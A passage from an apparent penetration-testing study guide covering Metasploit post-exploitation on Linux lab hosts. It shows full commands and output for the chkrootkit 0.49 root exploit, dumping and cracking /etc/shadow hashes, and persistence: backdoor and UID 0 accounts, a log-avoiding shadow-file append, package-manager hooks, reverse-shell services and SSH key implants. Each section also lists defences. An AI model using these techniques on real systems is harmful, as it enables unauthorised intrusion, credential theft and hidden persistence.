  the host. Block 3.29 covers `checkcontainer`.

**Worked example.** You exploit Samba on 192.112.165.3, upgrade to
Meterpreter, and confirm you are root on Debian 8.11. You run
`enum_configs`, get seven loot files, and read `ldap.conf` first. It contains
a bind password, which is a credential you can reuse elsewhere.

**Lab question angle:** "Which module collects configuration files?"
Answer: `post/linux/gather/enum_configs`. "Where does it write them?"
Answer: `/root/.msf4/loot/`. "Which file often holds a credential?" Answer:
`ldap.conf`.

**Why it works and how defenders stop it:** configuration files are readable
by root, and you are root. They contain credentials because services need to
authenticate to each other. Defenders restrict file permissions, avoid
storing plaintext bind passwords, and use service accounts with minimal
rights.

**Memory aid:** one module, seven files, read `ldap.conf` first.

### 3.29 Linux Protections, System, and Container

**In one line:** `enum_protections` tells you which kernel defences are on,
`enum_system` dumps the whole host, and `checkcontainer` tells you whether
root is really root.

**Theory in simple words.** Three modules answer three different questions
before you try to escalate:

- `enum_protections` checks whether popular hardening mechanisms are in
  place: SMEP, SMAP, SELinux, PaX, and grsecurity. It also looks for
  installed applications that can hinder, prevent, or detect attacks, such
  as tripwire, snort, and apparmor. The module is meant to identify Linux
  Security Modules, antivirus, IDS/IPS, firewalls, sandboxes, and other
  security software.
- `enum_system` collects the host's basic facts into separate loot files:
  version, users, packages, services, cron jobs, disks, log files, and
  setuid binaries.
- `checkcontainer` reports whether the session is inside a container.

Analogy: before you pick a lock, check whether the door has an alarm, read
the building directory, and confirm you are not standing in a model home.

**How it works:**

1. `enum_protections` reads kernel parameters and package lists.
2. It prints one `[+]` line per protection it finds enabled.
3. `enum_system` runs a set of local commands and writes each result to its
   own loot file.
4. `checkcontainer` looks for container markers such as `.dockerenv`.
5. Together they decide whether a kernel exploit is worth trying, and whether
   escalating inside the container means anything.

**Hands-on: read the protections, then the system dump.**

The protections module:

```text
msf5 post(linux/gather/enum_protections) > set SESSION 3
msf5 post(linux/gather/enum_protections) > run

[*] Running module against 192.112.165.3 [victim-1]

[*] Info:
[+] Debian GNU/Linux 8
[+] Linux victim-1 5.4.0-88-generic #99-Ubuntu SMP Thu Sep 23 17:29:00 UTC
    2021 x86_64 GNU/Linux
[*] Finding system protections...
[+] ASLR is enabled
[+] SMEP is enabled
[+] SMAP is enabled
[+] Yama is installed and enabled
[*] Finding installed applications...
[+] iptables found: /sbin/iptables
[+] tcpdump found: /usr/sbin/tcpdump
[+] wireshark found: /usr/bin/wireshark
```

Part by part:

- `Debian GNU/Linux 8` and the kernel string are the host's identity. The
  kernel is 5.4.0-88, which is much newer than Debian 8 shipped with.
- `ASLR is enabled` means address space layout randomisation is on, so
  hardcoded addresses in an exploit will not work.
- `SMEP` and `SMAP` are CPU features that stop the kernel from executing or
  reading user-space memory. Both enabled means most kernel exploits need a
  bypass.
- `Yama` is the Linux Security Module that restricts `ptrace`. Enabled means
  you cannot attach to another process as easily.
- `iptables`, `tcpdump`, and `wireshark` are installed. That is unusual on a
  server and suggests this host is used for network work, or that the image
  was built for a lab.

The system dump:

```text
msf5 post(linux/gather/enum_system) > run

[+] Info:
[+] Debian GNU/Linux 8
[+] Linux victim-1 5.4.0-88-generic #99-Ubuntu SMP Thu Sep 23 17:29:00 UTC
    2021 x86_64 GNU/Linux
[+] Module running as "root" user

[*] Linux version stored in /root/.msf4/loot/..._linux.enum.syste_558752.txt
[*] User accounts stored in /root/.msf4/loot/..._linux.enum.syste_000066.txt
[*] Installed Packages stored in
    /root/.msf4/loot/..._linux.enum.syste_461525.txt
[*] Running Services stored in
    /root/.msf4/loot/..._linux.enum.syste_298160.txt
[*] Cron jobs stored in /root/.msf4/loot/..._linux.enum.syste_837336.txt
[*] Disk info stored in /root/.msf4/loot/..._linux.enum.syste_797064.txt
[*] Logfiles stored in /root/.msf4/loot/..._linux.enum.syste_910866.txt
[*] Setuid/setgid files stored in
    /root/.msf4/loot/..._linux.enum.syste_227565.txt
```

The paths are shortened here to `...` because each one is a full
`/root/.msf4/loot/20211126231320_Linux_PE_192.112.165.3_...` path. The
suffix after `syste_` is the only part that differs, and it is what you use
to tell the files apart.

How to read the list:

- `User accounts` is `/etc/passwd` and the account list. Look for accounts
  with a real shell.
- `Installed Packages` tells you the distribution and the software versions,
  which is how you find a vulnerable package.
- `Running Services` is the process list. A service running as root with a
  writable configuration is an escalation path.
- `Cron jobs` is the scheduled task list. A cron job that runs a script from
  a writable directory is the classic Linux escalation.
- `Setuid/setgid files` is the list of binaries that run with elevated
  rights. This is the first file to read when you are not root.
- `Logfiles` is the list of log files, which tells you what the host records.

The container check:

```text
msf5 post(linux/gather/enum_system) > use post/linux/gather/checkcontainer
```

`checkcontainer` looks for `.dockerenv`, cgroup entries, and other markers.
If the session is in a container, root inside it is not root on the host, and
the escalation path is a container escape rather than a kernel exploit. The
`ls` output in block 3.6 showed `.dockerenv` in the root directory, which is
the same signal.

**Useful variations:**

- `use post/linux/gather/enum_users_history` for `.bash_history` and friends.
- `use post/linux/gather/enum_network` for interfaces and routes.
- `use post/multi/recon/local_exploit_suggester` to list local exploits that
  match the kernel and packages.
- `use post/linux/gather/checkvm` to confirm virtualisation.

**Common mistakes and fixes:**

- Trying a kernel exploit with SMEP and SMAP enabled. Fix: most public
  exploits need a bypass. Read `enum_protections` first.
- Treating root in a container as game over. Fix: run `checkcontainer`. The
  host is a different target.
- Reading only the setuid list. Fix: cron jobs and running services are
  often easier than a setuid binary.
- Forgetting that the loot paths are long and similar. Fix: use the suffix
  after `syste_` to tell them apart.

**Worked example.** You are root on 192.112.165.3. `enum_protections` shows
ASLR, SMEP, SMAP, and Yama all enabled, so a kernel exploit is a bad bet.
`enum_system` writes eight loot files. You read the setuid list and the cron
list, and the cron list shows a job running a script from `/tmp`, which is
world writable. That is your escalation path on the next host.

**Lab question angle:** "Which module checks SMEP and SMAP?" Answer:
`post/linux/gather/enum_protections`. "Which module tells you the session is
in a container?" Answer: `post/linux/gather/checkcontainer`. "Which loot
file do you read first when you are not root?" Answer: the setuid/setgid
list.

**Why it works and how defenders stop it:** these modules only read local
files and kernel parameters, so there is nothing to exploit. They work
because a compromised account can read its own system's configuration.
Defenders reduce what the account can read, and they treat the presence of
enumeration tooling as an incident.

**Memory aid:** protections decide the exploit, system gives the map,
container decides whether root counts.

### 3.30 Linux Privilege Escalation with chkrootkit

**In one line:** chkrootkit 0.49 runs a file called `update` from `/tmp` as
root, so a cron job that runs chkrootkit becomes a root shell.

**Theory in simple words.** The privilege escalation techniques you can use
on Linux depend on the kernel version and the distribution release. MSF
offers very little for Linux kernel exploits, but in some cases there is a
module for a vulnerable service or program, and that is often enough.

chkrootkit is a rootkit scanner. Version 0.49 has a local privilege
escalation: it runs `find` on `/tmp` and executes a file named `update` if it
finds one. The module writes a payload to `/tmp/update` and waits for a cron
job to run chkrootkit as root. When the scan reaches `/tmp`, the payload
runs as root.

Analogy: a security guard who checks every parcel in the lobby by opening it.
Leave a parcel that opens itself, and the guard does the work for you.

**How it works:**

1. You land a low-privilege shell on a Linux host.
2. `ps aux` shows a process running a script that calls chkrootkit.
3. `cat` the script to confirm the schedule.
4. `chkrootkit -V` confirms version 0.49.
5. `search chkrootkit` finds `exploit/unix/local/chkrootkit`.
6. The module writes a payload to `/tmp/update` and waits.
7. The cron job runs chkrootkit as root, and chkrootkit runs the payload.
8. The payload connects back twice, and you get a root shell.

**Hands-on: find the cron job, then wait for it.**

The account and the process list:

```text
jackie:x:1000:1000:,,,:/home/jackie:/bin/bash
jackie@victim-1:~$ ps aux
USER    PID   %CPU %MEM  VSZ    RSS   TTY  STAT START  TIME  COMMAND
root      1   0.0  0.0   4624   768   ?    Ss   00:16  0:00  /bin/sh -c
    /usr/local/bin/start.sh
root      7   0.0  0.0   55204  20624 ?    S    00:16  0:00  /usr/bin/python
    /usr/bin/supervisord -n
root     12   0.0  0.0   28352  2572  ?    Ss   00:16  0:00  /usr/sbin/cron
root     22   0.0  0.0   72292  3208  ?    Ss   00:16  0:00  /usr/sbin/sshd
root     33   0.0  0.0   9916   2700  ?    S    00:17  0:00  /bin/bash
    /bin/check-down
root   2080   0.0  0.0   101548 7044  ?    Ss   00:21  0:00  sshd: jackie
    [priv]
jackie 2091   0.0  0.0   103848 5536  ?    S    00:21  0:00  sshd:
    jackie@notty
jackie 2092   0.0  0.0   18372  3076  ?    Ss   00:21  0:00  -bash
jackie 2505   0.0  0.0   18504  3536  ?    S    00:22  0:00  /bin/bash -i
jackie 2929   0.0  0.0   1140   1024  ?    S    00:23  0:00  /tmp/QWxar
jackie 2938   0.0  0.0   4624   776   ?    S    00:24  0:00  /bin/sh
jackie 2939   0.0  0.0   18504  3456  ?    S    00:24  0:00  /bin/bash -i
root   4579   0.0  0.0   4528   752   ?    S    00:27  0:00  sleep 60
jackie 4580   0.0  0.0   34396  2968  ?    R    00:27  0:00  ps aux
```

Part by part:

- `jackie` is uid 1000, an ordinary user with a real shell.
- PID 33 is `/bin/bash /bin/check-down`, running as root. A script with a
  name like that is worth reading.
- PID 4579 is `sleep 60`, also as root. That is the script's loop sleeping.
- PID 2929 is `/tmp/QWxar`, a binary in `/tmp` owned by jackie. That is the
  Meterpreter payload from the Samba exploit.

Read the script:

```text
jackie@victim-1:~$ cat /bin/check-down
#!/bin/bash
while :
do
/usr/local/bin/chkrootkit/chkrootkit -x > /dev/null 2>&1
sleep 60
done
```

The loop runs chkrootkit every 60 seconds as root and throws the output away.
That is the vulnerability: a root process runs a tool that executes a file
from a world-writable directory, on a schedule you can predict.

Confirm the version:

```text
chkrootkit -V
chkrootkit version 0.49
```

0.49 is the vulnerable version. Then find the module:

```text
msf5 auxiliary(scanner/ssh/ssh_login) > search chkrootkit

   #  Name                          Rank    Check
   -  ----                          ----    -----
   0  exploit/unix/local/chkrootkit  manual  Yes
```

A rank of `manual` means the module needs a human decision, because the
timing depends on the cron schedule. `Check Yes` means it can test the
target first.

Run it:

```text
msf5 exploit(unix/local/chkrootkit) > exploit

[*] Started reverse TCP double handler on 192.124.219.2:4444
[!] Rooting depends on the crontab (this could take a while)
[*] Payload written to /tmp/update
[*] Waiting for chkrootkit to run via cron...
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command: echo 11D5wg9247jbeNAVk;
[*] Writing to socket A
[*] Writing to socket B
[*] Reading from sockets...
[*] Reading from socket A
[*] A: "11D5wg9247jbeNAVk\r\n"
[*] Matching...
[*] B is input...
[*] Command shell session 3 opened (192.124.219.2:4444 ->
    192.124.219.3:58238)
[+] Deleted /tmp/update
```

How to read it:

- `reverse TCP double handler` is the key phrase. The module needs two
  connections, not one, because it has to prove the payload is running as
  root and not as the user who wrote it.
- `Rooting depends on the crontab` is the warning. You may wait up to the
  cron interval, which here is 60 seconds.
- `Payload written to /tmp/update` is the file chkrootkit will execute.
- `Accepted the first client connection` and `Accepted the second` are the
  two halves of the check.
- `Command: echo 11D5wg9247jbeNAVk;` is a random string the module sends to
  one socket and expects back on the other. If it comes back, both
  connections belong to the same payload.
- `A: "11D5wg9247jbeNAVk\r\n"` and `Matching...` and `B is input...` are the
  match succeeding.
- `Command shell session 3 opened` is the root shell.
- `Deleted /tmp/update` is cleanup. The module removes the file it wrote.

Then confirm:

```text
/bin/bash -i
bash: cannot set terminal process group (28): Inappropriate ioctl for device
bash: no job control in this shell
root@victim-1:~# whoami
whoami
```

The two bash warnings are normal for a shell with no terminal. `whoami`
prints `root`, which is the proof. The capture ends before the output line,
so the value is below the visible area.

**Useful variations:**

- `set LPORT 443` when the target's firewall allows only common ports.
- `check` before `exploit` to confirm the target is vulnerable.
- `use post/multi/recon/local_exploit_suggester` to find other local
  escalation paths on the same host.

**Common mistakes and fixes:**

- Expecting an instant shell. Fix: the exploit waits for the cron job. Give
  it at least one interval.
- Killing the session while it waits. Fix: the module needs the shell alive
  to write the payload and to catch the connections.
- Running it on a host with no chkrootkit cron job. Fix: the module needs
  something to trigger it. Check `ps aux` and the cron files first.
- Reading the double handler as a bug. Fix: it is the root check.

**Worked example.** You land as `jackie` on victim-1. `ps aux` shows
`/bin/check-down` running as root every 60 seconds. You read the script and
see chkrootkit. `chkrootkit -V` says 0.49. You run the module, it writes
`/tmp/update`, and within a minute the double handler completes and session 3
opens as root.

**Lab question angle:** "Which file does chkrootkit execute?" Answer:
`/tmp/update`. "Why does the module use a double handler?" Answer: it needs
two connections to confirm the payload is running as root. "Which version is
vulnerable?" Answer: 0.49.

**Why it works and how defenders stop it:** a root cron job runs a tool that
trusts a world-writable directory. Defenders patch chkrootkit, run scans from
a non-root account, and mount `/tmp` with `noexec`.

**Memory aid:** root runs the scanner, the scanner runs `/tmp/update`.

### 3.31 Dumping Hashes with Hashdump

**In one line:** on Linux, `hashdump` is not a Meterpreter command; the post
module reads `/etc/shadow` and unshadows it for John.

**Theory in simple words.** Linux password hashes are stored in
`/etc/shadow`, and only root or a user with root privileges can read that
file. The `post/linux/gather/hashdump` module dumps the account hashes and
also unshadows them, which means it combines `/etc/passwd` and `/etc/shadow`
into the single-file format that John the Ripper expects.

Analogy: the shadow file is the sealed envelope, the passwd file is the
address on the front, and unshadowing is putting the letter back in the
envelope so the cracker can read it.

**How it works:**

1. You have a Meterpreter session as root.
2. `hashdump` fails, because that command is Windows-only.
3. `use post/linux/gather/hashdump` loads the module.
4. `set SESSION` points it at your session.
5. The module reads `/etc/shadow` and `/etc/passwd`.
6. It writes three loot files: shadow, passwd, and the unshadowed
   combination.
7. You feed the unshadowed file to John or Hashcat.

**Hands-on: the wrong command, then the right module.**

The failure:

```text
meterpreter > hashdump
[-] Unknown command: hashdump.
```

That is the whole lesson in one line. The Linux Meterpreter build does not
ship the Windows `hashdump` command. The session is root, so the problem is
not privilege:

```text
meterpreter > sysinfo
Computer     : 192.101.173.3
OS           : Debian 8.11 (Linux 5.4.0-88-generic)
Architecture : x64
Meterpreter  : x86/linux

meterpreter > getuid
Server username: uid=0, gid=0, euid=0, egid=0
```

The module:

```text
msf5 exploit(linux/samba/is_known_pipename) > use post/linux/gather/hashdump
msf5 post(linux/gather/hashdump) > set SESSION 3
msf5 post(linux/gather/hashdump) > run

[+] Unshadowed Password File:
    /root/.msf4/loot/
    20211127211029_hashdump_192.101.173.3_linux.hashes_079440.txt
[*] Post module execution completed
```

Then the loot:

```text
msf5 post(linux/gather/hashdump) > loot

Loot
====

host           service       type          name
----           -------       ----          ----
192.101.173.3  linux.shadow  shadow.txt
192.101.173.3  linux.passwd  passwd.txt
192.101.173.3  linux.hashes  unshadowed_passwd.pwd
```

The `content` and `path` columns are dropped here to fit the page. The three
files are:

- `shadow.txt` is a copy of `/etc/shadow`, with the hashes and the ageing
  fields.
- `passwd.txt` is a copy of `/etc/passwd`, with the usernames, UIDs, and home
  directories.
- `unshadowed_passwd.pwd` is the two files merged into
  `user:hash:rest` lines, which is the format John reads directly.

The `[+] Unshadowed Password File` line is the one to copy. That is the file
you hand to the cracker.

**Useful variations:**

- `john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed_passwd.pwd`
  to crack the hashes.
- `hashcat -m 1800 unshadowed_passwd.pwd rockyou.txt` for SHA-512 crypt
  hashes, which is what modern Linux uses.
- `use post/linux/gather/enum_users_history` to find passwords typed on the
  command line, which is often faster than cracking.

**Common mistakes and fixes:**

- Running `hashdump` in a Linux session. Fix: use the post module. The
  command does not exist on this platform.
- Running the module as a non-root user. Fix: `/etc/shadow` is root-only. The
  module fails or returns nothing.
- Feeding `shadow.txt` to John. Fix: John needs the unshadowed file. Use the
  path from the `[+]` line.
- Forgetting that the hash format depends on the distribution. Fix: Debian 8
  uses SHA-512 crypt, which is mode 1800 in Hashcat.

**Worked example.** You are root on 192.101.173.3. `hashdump` returns
"Unknown command", so you run `post/linux/gather/hashdump` with `SESSION 3`.
It writes three files and prints the unshadowed path. You copy that path and
run John against it with the rockyou wordlist.

**Lab question angle:** "Where are Linux hashes stored?" Answer:
`/etc/shadow`. "What does unshadowing do?" Answer: it merges passwd and
shadow into the format a cracker expects. "Why does `hashdump` fail?"
Answer: it is a Windows Meterpreter command.

**Why it works and how defenders stop it:** the hashes must be readable by
the system to authenticate users, and root can read them. Defenders use
strong hashing, long passwords, and MFA, so that a stolen hash is expensive
to crack and insufficient on its own.

**Memory aid:** Windows has the command, Linux has the module.

### 3.32 Persistence on Linux: Accounts and Groups

**In one line:** the simplest Linux persistence is an account you control, and
there are four ways to make one that survives a reboot.

**Theory in simple words.** Persistence consists of the techniques
adversaries use to keep access to systems across restarts, changed
credentials, and other interruptions that could cut off their access.
Gaining an initial foothold is not enough. You need to set up and maintain
persistent access. The techniques you can use depend on the target's
configuration.

On Linux, accounts live in `/etc/passwd`, `/etc/shadow`, and `/etc/group`.
Anything you add to those files survives a reboot, because they are files on
disk. That makes account creation the most reliable persistence and the
easiest to find.

Analogy: adding a name to the guest list at the door. It works every night,
and it is also the first thing the owner checks.

**How it works:**

1. You have a root shell.
2. `passwd root` changes the root password to one you know.
3. `useradd -m <name> -s /bin/bash` creates a new account with a home
   directory and a real shell.
4. `passwd <name>` sets its password.
5. `usermod -aG root <name>` adds it to the root group.
6. `usermod -u 15 <name>` moves its UID into the system range.
7. Every one of these is a line in a file that survives a reboot.

**Hands-on: four changes to the account database.**

Change root's password:

```text
root@victim-1:/tmp# passwd root
Enter new UNIX password: password123
Retype new UNIX password: password123
passwd: password updated successfully
```

This is the fastest persistence and the loudest. The real owner loses access,
and the change is obvious the moment anyone tries to log in.

Add a normal account:

```text
root@victim-1:/tmp# useradd -m alexis -s /bin/bash
root@victim-1:/tmp# passwd alexis
Enter new UNIX password: password321
Retype new UNIX password: password321
passwd: password updated successfully
```

`-m` creates the home directory, and `-s /bin/bash` gives the account a real
shell. Without `-s`, the account gets `/bin/sh` or no shell at all, depending
on the distribution's defaults.

Add a second account and put it in the root group:

```text
root@victim-1:~# useradd -m ftp -s /bin/bash
root@victim-1:~# passwd ftp
Enter new UNIX password: password123
Retype new UNIX password: password123

root@victim-1:~# groups root
root : root
root@victim-1:~# usermod -aG root ftp
root@victim-1:~# groups ftp
ftp : ftp root
```

Part by part:

- `groups root` prints the groups root belongs to. The output `root : root`
  means the user `root` is in the group `root`.
- `usermod -aG root ftp` adds `ftp` to the group `root`. The `-a` is
  essential: without it, `-G` replaces every group the user is in.
- `groups ftp` confirms the change: `ftp : ftp root`. The account is now in
  its own group and in root's group.

Group membership is not the same as being root, but files and directories
owned by group `root` with group read or write permission are now reachable.
On many systems that includes configuration files and scripts.

Move the UID into the system range:

```text
root@victim-1:~# usermod -u 15 ftp
root@victim-1:~# cat /etc/passwd
...
ftp:x:15:1001::/home/ftp:/bin/bash
```

`usermod -u 15` changes the UID to 15. Ordinary users start at 1000, so a UID
below 1000 is in the range reserved for system accounts. Some tools and
policies treat low UIDs differently, and a UID that looks like a system
account is less likely to be noticed in a list.

The `/etc/passwd` line reads left to right as: name `ftp`, password
placeholder `x` (the real hash is in `/etc/shadow`), UID 15, GID 1001, empty
GECOS field, home `/home/ftp`, shell `/bin/bash`.

**Useful variations:**

- `useradd -o -u 0 backdoor` creates a second account with UID 0, which is
  root by number. It is the most powerful and the most obvious.
- `echo 'user:hash' >> /etc/shadow` adds an account without `useradd`, which
  avoids the command being logged.
- `usermod -aG sudo ftp` on Ubuntu or Debian gives the account sudo rights.
- `chsh -s /bin/bash ftp` changes the shell of an existing account.

**Common mistakes and fixes:**

- Using `usermod -G root ftp` without `-a`. Fix: it removes the user from
  every other group. Always use `-aG`.
- Creating an account with no shell. Fix: `-s /bin/bash`. Without it, SSH
  will refuse the login.
- Forgetting that `/etc/shadow` needs a valid hash. Fix: use `passwd`, which
  writes the correct format for the distribution.
- Assuming a UID of 15 grants root. Fix: it does not. Only UID 0 is root.
  The low UID is camouflage, not privilege.

**Worked example.** You are root on victim-1. You add `ftp` with a home
directory and a bash shell, set its password, add it to the root group, and
change its UID to 15. You now have an account that survives a reboot, can
read group-root files, and looks like a system account in a user list.

**Lab question angle:** "Which file holds the accounts?" Answer:
`/etc/passwd`, with the hashes in `/etc/shadow`. "What does `-aG` do?"
Answer: appends the user to a group without removing the others. "Which UID
is root?" Answer: 0.

**Why it works and how defenders stop it:** the account database is a set of
files that root can edit, and the system trusts them at boot. Defenders
monitor `/etc/passwd`, `/etc/shadow`, and `/etc/group` for changes, alert on
new UID 0 accounts, and review group membership regularly.

**Memory aid:** password, account, group, UID: four lines that survive.

### 3.33 Persistence on Linux: Modules

**In one line:** the Linux persistence modules cover package hooks, init
services, and SSH keys, and each one needs a payload set explicitly.

**Theory in simple words.** MSF ships persistence modules for Linux, and they
fall into three families:

- Package manager hooks. `apt_package_manager_persistence` writes a hook that
  runs your payload the next time `apt` does anything. On a server that gets
  updates, that is a reliable trigger.
- Service persistence. `service_persistence` writes an init script or a
  systemd unit that starts your payload at boot.
- SSH key persistence. `sshkey_persistence` adds your public key to
  `authorized_keys` for one user or for every user on the box.

Analogy: three ways to be let in again. Leave a note for the maintenance
crew, add yourself to the startup checklist, or copy your key.

**How it works:**

1. `search platform:linux persistence` lists the modules.
2. You pick one that fits the target's init system and package manager.
3. You set `SESSION` to a root session.
4. You set a payload. Most of these modules do not choose one for you.
5. The module writes its files and starts the payload.
6. You exit and catch the new session to prove it works.

**Hands-on: three modules, three mechanisms.**

The search:

```text
msf5 exploit(unix/local/chkrootkit) > search platform:linux persistence

   #  Name                                                Rank       Check
   -  ----                                                ----       -----
   0  exploit/linux/local/apt_package_manager_persistence  excellent  No
   1  exploit/linux/local/autostart_persistence            excellent  No
   2  exploit/linux/local/bash_profile_persistence         normal     No
   3  exploit/linux/local/cron_persistence                 excellent  No
   4  exploit/linux/local/rc_local_persistence             excellent  No
   5  exploit/linux/local/service_persistence              excellent  No
   6  exploit/linux/local/yum_package_manager_persistence  excellent  No
   7  post/linux/manage/sshkey_persistence                 excellent  No
```

The names are self-describing. `apt` and `yum` are the two package managers.
`rc.local` is the old boot script. `cron` is the scheduler. `bash_profile`
runs at login. `autostart` is the desktop. `service` is the init system.

The APT hook:

```text
msf5 exploit(linux/local/apt_package_manager_persistence) > show options

Module options (exploit/linux/local/apt_package_manager_persistence):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   BACKDOOR_NAME                   no        Name of binary to write
   HOOKNAME                        no        Name of hook file to write
   SESSION                         yes       The session to run on

Exploit target:

   Id  Name
   --  ----
   0   Automatic
```

`Automatic` means the module detects the package manager and writes the right
hook. The hook runs as root, because `apt` runs as root.

The payload error:

```text
[-] Exploit failed: A payload has not been selected.
[*] Exploit completed, but no session was created.
```

This is the most common failure with the persistence modules. They do not
pick a payload for you. You have to set one that matches the target's
architecture and available interpreters.

The service module:

```text
msf5 exploit(linux/local/service_persistence) > set payload cmd/unix/
set payload cmd/unix/bind_netcat  set payload cmd/unix/reverse_python
set payload cmd/unix/reverse_netcat  set payload cmd/unix/reverse_python_ssl
msf5 exploit(linux/local/service_persistence) > set payload
    cmd/unix/reverse_python
payload => cmd/unix/reverse_python
```

The tab completion lists four payloads. `reverse_python` is the safest
choice, because Python is installed on almost every Linux host. `bind_netcat`
needs netcat and an inbound port. `reverse_python_ssl` needs Python with SSL
support.

The options:

```text
Module options (exploit/linux/local/service_persistence):

   Name        Current Setting  Required  Description
   ----        ---------------  --------  -----------
   SERVICE                      no        Name of service to create
   SESSION     4                yes       The session to run on
   SHELLPATH   /usr/local/bin   yes       Writable path to put our shell
   SHELL_NAME                   no        Name of shell file to write

Payload options (cmd/unix/reverse_python):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST                   yes       The listen address
   LPORT  4444             yes       The listen port
   SHELL  /bin/bash        yes       The system shell to use.
```

`SHELLPATH` must be writable and must be in the service's `PATH`.
`/usr/local/bin`
is the usual choice. `SHELL` is the shell the Python payload spawns, and
`/bin/bash` gives you a real one.

The SSH key module:

```text
msf5 post(linux/manage/sshkey_persistence) > set CREATESSHFOLDER true
msf5 post(linux/manage/sshkey_persistence) > set SESSION 4
msf5 post(linux/manage/sshkey_persistence) > info

       Name: SSH Key Persistence
     Module: post/linux/manage/sshkey_persistence
   Platform: Linux
       Rank: Excellent

Basic options:

  Name             Current Setting       Required  Description
  ----             ---------------       --------  -----------
  CREATESSHFOLDER  true                  yes       Create .ssh if missing
  PUBKEY                                 no        Public key file to use
  SESSION          4                     yes       The session to run on
  SSHD_CONFIG      /etc/ssh/sshd_config  yes       sshd_config file
  USERNAME                               no        User to add key to

Description:
  This module will add an SSH key to a specified user (or all), to
  allow remote login via SSH at any time.
```

`CREATESSHFOLDER true` creates `.ssh` when the user does not have one, which
is common for service accounts. `USERNAME` blank means every user on the box,
which is thorough and noisy. `SSHD_CONFIG` is read to check whether key
authentication is allowed at all.

**Useful variations:**

- `set USERNAME root` on `sshkey_persistence` to target one account.
- `set PUBKEY /root/.ssh/id_rsa.pub` to use a key you already have instead of
  generating one.
- `use exploit/linux/local/cron_persistence` for a cron-based mechanism when
  the init system is unknown.
- `use exploit/linux/local/rc_local_persistence` on older distributions that
  still run `/etc/rc.local`.

**Common mistakes and fixes:**

- Running a persistence module with no payload. Fix: `set payload` first.
  The error is explicit.
- Choosing `reverse_python` on a host with no Python. Fix: check with
  `which python` or use `reverse_netcat`.
- Writing the shell to a directory the service cannot read. Fix: use
  `/usr/local/bin` or `/tmp`, and check the permissions.
- Adding a key for every user. Fix: set `USERNAME` to the account you want.
  Fewer changes means less evidence.

**Worked example.** You are root on victim-1 and want access after a reboot.
You run `service_persistence` with `cmd/unix/reverse_python`, `SHELLPATH
/usr/local/bin`, and `SESSION 4`. It writes a shell and an init script. You
exit the session, start a handler, and the payload connects back at the next
boot or service restart.

**Lab question angle:** "Which payload is the safest choice for
`service_persistence`?" Answer: `cmd/unix/reverse_python`, because Python is
almost always installed. "What does `CREATESSHFOLDER` do?" Answer: it creates
`.ssh` when the user has none. "Why did the module say no payload was
selected?" Answer: the persistence modules do not choose one for you.

**Why it works and how defenders stop it:** package hooks, init scripts, and
`authorized_keys` are all legitimate mechanisms that run code automatically.
Defenders baseline them, alert on new files in `/etc/apt/apt.conf.d` and
`/etc/init.d`, and review `authorized_keys` for every account.

**Memory aid:** hook, service, key: three ways back in.

### 3.34 Armitage

**In one line:** Armitage is a Java GUI that drives msfconsole and draws the
network as a graph of hosts you own.

**Theory in simple words.** Armitage is a free Java-based GUI front-end for
the Metasploit Framework, developed by Raphael Mudge. It is used to simplify
network discovery, exploitation, and post exploitation. It provides four
things:

- It visualises targets.
- It automates port scanning.
- It automates exploitation.
- It automates post exploitation.

Armitage requires the Metasploit Framework database and the Metasploit
backend services to be enabled and running, because it is a client, not a
separate tool. It comes pre-packaged with Kali Linux and other penetration
testing distributions.

Analogy: a dashboard on top of the same engine. Every button sends a command
to msfconsole underneath.

**How it works:**

1. You start the Metasploit database and backend services.
2. You start Armitage, and it connects to the backend.
3. You add a target range, and Armitage runs a scan.
4. Discovered hosts appear as icons in a graph.
5. You pick a host, and Armitage suggests modules that match its ports.
6. A successful exploit turns the host icon into a compromised node.
7. The credentials pane collects the hashes and passwords from every host.

**Hands-on: read the interface.**

The capture on page 59 is the Armitage window after a scan and several
exploits. The layout has three panes:

```text
+----------------+--------------------------------+
|Module tree     |Graph pane                      |
|ms04_011_lsass  |192.168.1.201  192.168.1.203    |
|ms08_067_netapi |192.168.1.204  192.168.1.205    |
|psexec          |192.168.1.206                   |
|smb_relay       |labels: NT AUTHORITY\SYSTEM     |
|ssh             |XEN-XP-PATCHED, XEN-2K3-FUZZ    |
+----------------+--------------------------------+
|Credentials table for 192.168.1.201              |
|Administrator, Guest, HelpAssistant,             |
|SUPPORT_388945a0, victim                         |
+-------------------------------------------------+
```

Part by part:

- The left pane is the module tree. It lists exploit modules by name:
  `ms04_011_lsass`, `ms04_031_netdde`, `ms05_039_pnp`, `ms06_025_rasmans_reg`,
  `ms06_025_rras`, `ms06_040_netapi`, `ms06_066_nwapi`, `ms06_066_nwwks`,
  `ms06_070_wkssvc`, `ms07_029_msdns_zonename`, `ms08_067_netapi`,
  `ms09_050_smb2_negotiate_func_index`, `ms10_061_spoolss`,
  `netidentity_xlerpcpipe`, `psexec`, `smb_relay`,
  `timbuktu_plughntcommand_bof`, `smtp`, and `ssh`.
- The graph pane shows five compromised hosts: 192.168.1.201, 192.168.1.203,
  192.168.1.204, 192.168.1.205, and 192.168.1.206. Each node carries a
  session label, and the labels include `NT AUTHORITY\SYSTEM`,
  `XEN-XP-PATCHED`, and `XEN-2K3-FUZZ`.
- The bottom pane is a credentials table for 192.168.1.201. It lists
  Administrator, Guest, HelpAssistant, SUPPORT_388945a0, and victim, with
  truncated NTLM hashes.

The host names are the story. `XEN-XP-PATCHED` is a patched Windows XP
machine, and `XEN-2K3-FUZZ` is a Windows Server 2003 machine. Those are the
kinds of hosts the `ms0x` modules target, which is why the module tree is
full of them.

**Useful variations:**

- `armitage -h` shows the command-line options, including a headless mode.
- `msfconsole` and Armitage can run at the same time against the same
  database, but not against the same session cleanly.
- Cortana is Armitage's scripting language. It automates the same actions
  from a script.

**Common mistakes and fixes:**

- Starting Armitage with no database. Fix: start PostgreSQL and the MSF
  backend first. Armitage is a client.
- Expecting Armitage to work without msfconsole's modules. Fix: it uses the
  same module tree. If a module is missing, it is missing in both.
- Reading the graph as a network map. Fix: it shows hosts you have touched,
  not every host on the network.
- Using Armitage for a report. Fix: it has no reporting. Use the database and
  msfconsole for evidence.

**Worked example.** You start the database and the backend, then Armitage.
You add 192.168.1.0/24 and scan. Five hosts appear. You right-click one, pick
a matching module, and run it. The node turns into a compromised host with a
SYSTEM label, and its hashes appear in the credentials pane.

**Lab question angle:** "Who wrote Armitage?" Answer: Raphael Mudge. "What
does it need to run?" Answer: the MSF database and backend services. "What
are the four things it automates?" Answer: visualising targets, port
